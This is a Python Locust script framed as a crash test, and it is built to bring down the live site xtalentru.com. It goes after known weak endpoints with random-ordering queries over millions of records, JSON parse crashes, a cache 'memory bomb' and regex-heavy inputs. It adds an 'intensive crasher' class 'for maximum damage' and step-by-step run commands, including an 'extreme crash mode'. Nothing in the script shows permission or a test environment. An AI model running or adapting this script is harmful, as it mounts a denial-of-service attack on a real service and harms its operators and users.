from locust import HttpUser, task, between
import uuid
import json
import random

class XTalentruCrasher(HttpUser):
    wait_time = between(0.1, 0.5)  # Very aggressive timing
    host = "https://xtalentru.com"
    
    @task(50)  # High weight - main crash vector
    def crash_public_resume_random(self):
        """Trigger Random() ordering on 2.4M records - GUARANTEED CRASH"""
        self.client.get("/api/list_resume", catch_response=True)
    
    @task(30)
    def crash_profile_document_json(self):
        """Trigger json.loads(None) crash"""
        fake_uuid = str(uuid.uuid4())
        self.client.get(f"/api/recruite/profile_document/{fake_uuid}", catch_response=True)
    
    @task(20)
    def crash_public_resume_post(self):
        """POST to public resume with search params - triggers unoptimized search"""
        payload = {
            "query": "python java react node angular vue docker kubernetes aws azure",
            "zipcode": random.choice(["10001", "90210", "60601", "77001", "85001"]),
            "city": random.choice(["New York", "Los Angeles", "Chicago", "Houston"]),
            "metroCity": "New York,Los Angeles,Chicago,Houston,Phoenix,Philadelphia,San Antonio,San Diego,Dallas,San Jose",
            "days": "30",
            "work_auth": "US Citizen,Green Card,H1B,OPT,EAD",
            "relocation": "Yes",
            "travel": "50%"
        }
        self.client.post("/api/list_resume", json=payload, catch_response=True)
    
    @task(15)
    def spam_cache_with_images(self):
        """Fill cache with unlimited timeout - memory bomb"""
        for _ in range(5):  # Multiple UUIDs per request
            fake_uuid = str(uuid.uuid4())
            self.client.get(f"/api/recruite/profile_document/{fake_uuid}", catch_response=True)
    
    @task(10)
    def trigger_regex_bomb(self):
        """Trigger metro regex parsing on 289K zipcode records"""
        payload = {
            "query": "developer",
            "metroCity": "New York!@#$%^&*()Chicago[]{}Houston;:Los Angeles<>?Phoenix~Dallas`=+Miami|Tampa\\Seattle/Portland"
        }
        self.client.post("/api/list_resume", json=payload, catch_response=True)

class IntensiveCrasher(HttpUser):
    """More aggressive crasher for maximum damage"""
    wait_time = between(0, 0.1)  # Almost no delay
    host = "https://xtalentru.com"
    
    @task
    def continuous_random_crash(self):
        """Continuously hit the Random() ordering endpoint"""
        self.client.get("/api/list_resume")
    
    @task  
    def json_crash_spam(self):
        """Spam JSON parse crashes"""
        fake_uuid = str(uuid.uuid4())
        self.client.get(f"/api/recruite/profile_document/{fake_uuid}")

# Usage Instructions:
# 1. Install locust: pip install locust
# 2. Run: locust -f crash_test.py --host=https://xtalentru.com
# 3. Open browser: http://localhost:8089
# 4. Set users: 50-100, spawn rate: 10/sec
# 5. Watch system crash in 30-60 seconds

# EXTREME CRASH MODE:
# locust -f crash_test.py --host=https://xtalentru.com --users 200 --spawn-rate 20 --headless --run-time 5m